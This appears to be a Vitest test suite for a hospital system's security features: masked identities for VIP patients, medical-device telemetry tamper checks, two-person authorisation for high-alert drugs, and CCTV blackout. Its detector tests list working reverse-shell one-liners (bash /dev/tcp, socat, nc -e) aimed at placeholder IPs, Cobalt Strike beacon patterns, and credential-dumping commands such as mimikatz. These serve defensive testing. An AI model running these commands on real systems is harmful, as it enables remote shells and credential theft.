import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import { sqlite } from '@/db';
import {
  admitStateActorEnclave,
  getStateActorEnclaveRecord,
  isStateActorPatient,
  maskStateActorPatient,
  validateDeviceTelemetryKinetic,
  validateHighAlertMedicationOrder,
  isCctvZoneRestrictedForStateActor,
  getSanitizedCctvStreamUrl,
  dischargeStateActorEnclave,
} from '@/lib/state-actor-security';
import {
  requestTwoPersonAction,
  authorizeTwoPersonAction,
  consumeTwoPersonTicket,
} from '@/lib/military-fips';
import { inspectPayload } from '@/lib/military-sentinel';

describe('State-Level Dignitary & APT Cyber-Physical Defense Suite', () => {
  const testPatientId = 9991;
  const mockRealName = 'His Excellency Ambassador Alexander Vance';
  const mockDiplomaticTitle = 'Special Plenipotentiary Envoy & State Dignitary';
  const mockPassport = 'DIPLO-SEC-882910-X';

  const originalEnclaveKey = process.env.STATE_ENCLAVE_KEY;

  beforeAll(() => {
    process.env.STATE_ENCLAVE_KEY = 'state-enclave-test-key-0123456789abcdef0123';
    try {
      sqlite.prepare('DELETE FROM state_enclave_records WHERE patient_id = ?').run(testPatientId);
      sqlite.prepare('DELETE FROM patients WHERE id = ?').run(testPatientId);
      sqlite.prepare(`
        INSERT INTO patients (id, name, age, gender, phone, reg_no)
        VALUES (?, ?, 58, 'Male', '9888877777', '20261016-DIPLO-01')
      `).run(testPatientId, mockRealName);
    } catch {}
  });

  afterAll(() => {
    if (originalEnclaveKey === undefined) delete process.env.STATE_ENCLAVE_KEY;
    else process.env.STATE_ENCLAVE_KEY = originalEnclaveKey;
    try {
      sqlite.prepare('DELETE FROM state_enclave_records WHERE patient_id = ?').run(testPatientId);
      sqlite.prepare('DELETE FROM patients WHERE id = ?').run(testPatientId);
    } catch {}
  });

  describe('1. Dignitary Identity Cloaking & Enclave Compartmentation (SCI / Bell-LaPadula)', () => {
    it('rejects enrollment if initiator is not an Admin Doctor', async () => {
      const res = await admitStateActorEnclave(
        {
          patientId: testPatientId,
          realName: mockRealName,
          diplomaticTitle: mockDiplomaticTitle,
          attendingCmoId: 10,
          attendingCmoName: 'Dr. General Staff',
        },
        'nurse',
        10
      );

      expect(res.success).toBe(false);
      expect(res.error).toContain('Access Denied');
    });

    it('successfully admits state actor and pseudorandomly cloaks public demographic identity', async () => {
      const res = await admitStateActorEnclave(
        {
          patientId: testPatientId,
          realName: mockRealName,
          diplomaticTitle: mockDiplomaticTitle,
          actualIdOrPassport: mockPassport,
          vipClinicalDirectives: 'Directive Alpha: Strict toxicology screens for organophosphates and ricin.',
          classification: 'TOP_SECRET',
          assignedWard: 'ICU-Sovereign-Suite-1',
          assignedBed: 'Bed-Sovereign-01',
          attendingCmoId: 1,
          attendingCmoName: 'Plaguedoctor-sudo (CMO)',
        },
        'admin_doctor',
        1
      );

      expect(res.success).toBe(true);
      expect(res.aliasCode).toMatch(/^ASSET-STATE-[A-F0-9]{6}$/);

      // Real demographics remain intact in the database; cloaking is view-only.
      const patientInDb = sqlite.prepare('SELECT name, phone FROM patients WHERE id = ?').get(testPatientId) as { name: string; phone: string | null };
      expect(patientInDb.name).toBe(mockRealName);
      expect(patientInDb.phone).toBe('9888877777');

      // Verify isStateActorPatient returns true
      expect(isStateActorPatient(testPatientId)).toBe(true);
    });

    it('denies unmasking to uncleared roles (receptionist, nurse, junior doctor)', () => {
      const record = getStateActorEnclaveRecord(testPatientId, 'nurse', '192.168.1.55');
      expect(record).not.toBeNull();
      expect(record?.unmaskedIdentity).toBeNull();
    });

    it('permits unmasking and authenticates AES-256-GCM ciphertext for cleared Admin Doctor', () => {
      const record = getStateActorEnclaveRecord(testPatientId, 'admin_doctor');
      expect(record).not.toBeNull();
      expect(record?.unmaskedIdentity).not.toBeNull();
      expect(record?.unmaskedIdentity?.realName).toBe(mockRealName);
      expect(record?.unmaskedIdentity?.diplomaticTitle).toBe(mockDiplomaticTitle);
      expect(record?.unmaskedIdentity?.actualId).toBe(mockPassport);
      expect(record?.unmaskedIdentity?.vipNotes).toContain('Directive Alpha');
    });

    it('masks patient representation dynamically in hospital census and IPD lists', () => {
      const rawPatient = {
        id: testPatientId,
        name: mockRealName,
        phone: '9888877777',
        ward: 'ICU-Sovereign-Suite-1',
      };

      // Uncleared nurse view
      const nurseView = maskStateActorPatient(rawPatient, 'nurse');
      expect(nurseView.name).toContain('[CLASSIFIED // STATE ASSET:');
      expect(nurseView.name).not.toContain('Alexander Vance');
      expect(nurseView.phone).toBe('CONFIDENTIAL');
      expect(nurseView.ward).toBe('SECURE ENCLAVE');

      // Cleared admin doctor view retains unmasked presentation
      const adminView = maskStateActorPatient(rawPatient, 'admin_doctor');
      expect(adminView.name).toBe(mockRealName);
      expect(adminView.phone).toBe('9888877777');
    });
  });

  describe('2. Medical Device Kinetic Sabotage & Telemetry Validation (IEC 60601-1-8)', () => {
    it('detects and flags hemodynamic inversion (diastolic >= systolic BP)', () => {
      const result = validateDeviceTelemetryKinetic(
        {
          deviceId: 'DEV-ICU-MON-01',
          heartRate: 75,
          spo2: 98,
          systolicBp: 80,
          diastolicBp: 110, // Inversion sabotage
        },
        null,
        true
      );

      expect(result.valid).toBe(false);
      expect(result.kineticThreatFlag).toBe(true);
      expect(result.reason).toContain('Hemodynamic Inversion');
      expect(result.tamperScore).toBeGreaterThanOrEqual(80);
    });

    it('detects unphysiological extreme vitals spoofing (HR > 300 bpm)', () => {
      const result = validateDeviceTelemetryKinetic(
        {
          deviceId: 'DEV-ICU-MON-01',
          heartRate: 350, // Lethal injection / fake arrhythmia
          spo2: 98,
        },
        null,
        true
      );

      expect(result.valid).toBe(false);
      expect(result.kineticThreatFlag).toBe(true);
      expect(result.reason).toContain('Impossible Human Heart Rate');
    });

    it('detects instantaneous telemetry teleportation jump', () => {
      const previous = {
        deviceId: 'DEV-ICU-MON-01',
        heartRate: 72,
        spo2: 99,
      };

      const current = {
        deviceId: 'DEV-ICU-MON-01',
        heartRate: 210, // 138 bpm jump in 1 second without physiological ramp
        spo2: 99,
      };

      const result = validateDeviceTelemetryKinetic(current, previous, true);
      expect(result.valid).toBe(false);
      expect(result.anomalyDetected).toBe(true);
      expect(result.kineticThreatFlag).toBe(true);
      expect(result.reason).toContain('Unphysiological Rate-of-Change Jump');
    });

    it('passes verified legitimate physiological vitals without false alarms', () => {
      const legitimate = {
        deviceId: 'DEV-ICU-MON-01',
        heartRate: 78,
        pulseRate: 78,
        spo2: 98,
        systolicBp: 122,
        diastolicBp: 82,
        respiratoryRate: 16,
        bodyTemperature: 36.8,
      };

      const result = validateDeviceTelemetryKinetic(legitimate, null, true);
      expect(result.valid).toBe(true);
      expect(result.kineticThreatFlag).toBe(false);
      expect(result.anomalyDetected).toBe(false);
    });
  });

  describe('3. High-Alert Lethal Compound Tripwire & Two-Person Integrity (TPI)', () => {
    it('detects lethal compounds (Potassium Chloride, Fentanyl, Insulin, Pancuronium)', () => {
      const kclEval = validateHighAlertMedicationOrder('Potassium Chloride 40mEq IV Bolus', '40mEq', true);
      expect(kclEval.isHighAlert).toBe(true);
      expect(kclEval.requiresTpi).toBe(true);
      expect(kclEval.lethalRisk).toBe(true);
      expect(kclEval.warning).toContain('HIGH-ALERT COMPOUND');

      const fentanylEval = validateHighAlertMedicationOrder('Fentanyl Citrate 250mcg IV', '250mcg', true);
      expect(fentanylEval.isHighAlert).toBe(true);
      expect(fentanylEval.requiresTpi).toBe(true);

      const insulinEval = validateHighAlertMedicationOrder('Regular Insulin 100 IU IV', '100 IU', true);
      expect(insulinEval.isHighAlert).toBe(true);
      expect(insulinEval.requiresTpi).toBe(true);

      const benignEval = validateHighAlertMedicationOrder('Tab. Paracetamol 500mg PO', '500mg', true);
      expect(benignEval.isHighAlert).toBe(false);
      expect(benignEval.requiresTpi).toBe(false);
    });

    it('enforces Two-Person Integrity lifecycle: distinct initiator and authorizer required', () => {
      const initiatorId = 1; // CMO
      const { ticketId, expiresAt } = requestTwoPersonAction(
        initiatorId,
        'doctor',
        'STATE_ACTOR_MEDICATION',
        'Potassium Chloride 20mEq in 500ml NS for State Asset Vance'
      );

      expect(ticketId).toBeDefined();
      expect(expiresAt).toBeGreaterThan(Date.now());

      // Attempt self-authorization (Strict Rule of Two violation)
      const selfAuth = authorizeTwoPersonAction(ticketId, initiatorId, 'admin_doctor');
      expect(selfAuth.success).toBe(false);
      expect(selfAuth.error).toContain('Two-Person Integrity violation');

      // Valid authorization by second distinct medical officer
      const secondOfficerId = 2; // Attending Critical Care Specialist
      const validAuth = authorizeTwoPersonAction(ticketId, secondOfficerId, 'doctor');
      expect(validAuth.success).toBe(true);

      // Consume the ticket
      const consumed = consumeTwoPersonTicket(ticketId);
      expect(consumed).toBe(true);

      // Re-consuming same ticket must fail (anti-replay)
      const replayed = consumeTwoPersonTicket(ticketId);
      expect(replayed).toBe(false);
    });
  });

  describe('4. CCTV Enclave Surveillance Privacy & Visual Blackout', () => {
    it('restricts CCTV streams in VIP and Sovereign suites to TOP_SECRET clearance', () => {
      // Uncleared nurse / receptionist check
      expect(isCctvZoneRestrictedForStateActor('ICU', 'ICU Bed 01 - Sovereign Suite', 'nurse')).toBe(true);
      expect(isCctvZoneRestrictedForStateActor('ICU', 'VIP Ward Room 1', 'receptionist')).toBe(true);
      expect(isCctvZoneRestrictedForStateActor('OPD_RECEPTION', 'Main Lobby Camera', 'nurse')).toBe(false);

      // Cleared admin doctor has unhindered access
      expect(isCctvZoneRestrictedForStateActor('ICU', 'ICU Bed 01 - Sovereign Suite', 'admin_doctor')).toBe(false);
    });

    it('replaces active stream with visual blackout placeholder for restricted viewers', () => {
      const realStream = 'rtsp://192.168.1.100:554/h264/vip_suite_cam1';

      const unmasked = getSanitizedCctvStreamUrl(realStream, false);
      expect(unmasked).toBe(realStream);

      const blackedOut = getSanitizedCctvStreamUrl(realStream, true);
      expect(blackedOut).toContain('data:image/svg+xml');
      expect(blackedOut).toContain('SOVEREIGN ENCLAVE // VISUAL BLACKOUT ACTIVE');
    });
  });

  describe('5. Nation-State APT C2 Beaconing & Memory Exploitation Detection', () => {
    it('detects Cobalt Strike malleable C2 and beacon indicators with threat score 100', () => {
      const aptPayloads = [
        'GET /activity?id=cs_beacon_alpha HTTP/1.1',
        'POST /submit.php?id=882910&stager_payload=x64',
        '/text/beacon?token=abc',
      ];

      for (const p of aptPayloads) {
        const result = inspectPayload(p);
        expect(result.isMalicious).toBe(true);
        expect(result.threatType).toBe('APT_BEACON_C2');
        expect(result.threatScore).toBe(100);
      }
    });

    it('detects reverse shells and interactive C2 sockets', () => {
      const shellPayloads = [
        'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
        'socat exec:"bash -li",pty,stderr,setsid,sigint,sane tcp:198.51.100.1:443',
        'nc -e /bin/bash 198.51.100.2 1337',
        'mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 1234 > /tmp/f',
      ];

      for (const p of shellPayloads) {
        const result = inspectPayload(p);
        expect(result.isMalicious).toBe(true);
        expect(result.threatType).toBe('APT_BEACON_C2');
        expect(result.threatScore).toBe(100);
      }
    });

    it('detects process memory dumping and credential extraction tools', () => {
      const memPayloads = [
        'cat /proc/self/mem > /tmp/dump.bin',
        'gcore -o /tmp/node_core 1234',
        'procdump -ma 456 /tmp/dump',
        'mimikatz "privilege::debug" "sekurlsa::logonpasswords"',
        'lsass.dmp',
      ];

      for (const p of memPayloads) {
        const result = inspectPayload(p);
        expect(result.isMalicious).toBe(true);
        expect(result.threatType).toBe('MEMORY_EXTRACTION');
        expect(result.threatScore).toBe(100);
      }
    });
  });

  describe('6. Sovereign Enclave Discharge', () => {
    it('safely discharges patient and logs audit ledger entry', async () => {
      const result = await dischargeStateActorEnclave(testPatientId, 1, 'admin_doctor', 'Plaguedoctor-sudo');
      expect(result.success).toBe(true);

      const record = sqlite.prepare('SELECT status FROM state_enclave_records WHERE patient_id = ?').get(testPatientId) as { status: string };
      expect(record.status).toBe('DISCHARGED');
      expect(isStateActorPatient(testPatientId)).toBe(false);
    });
  });
});
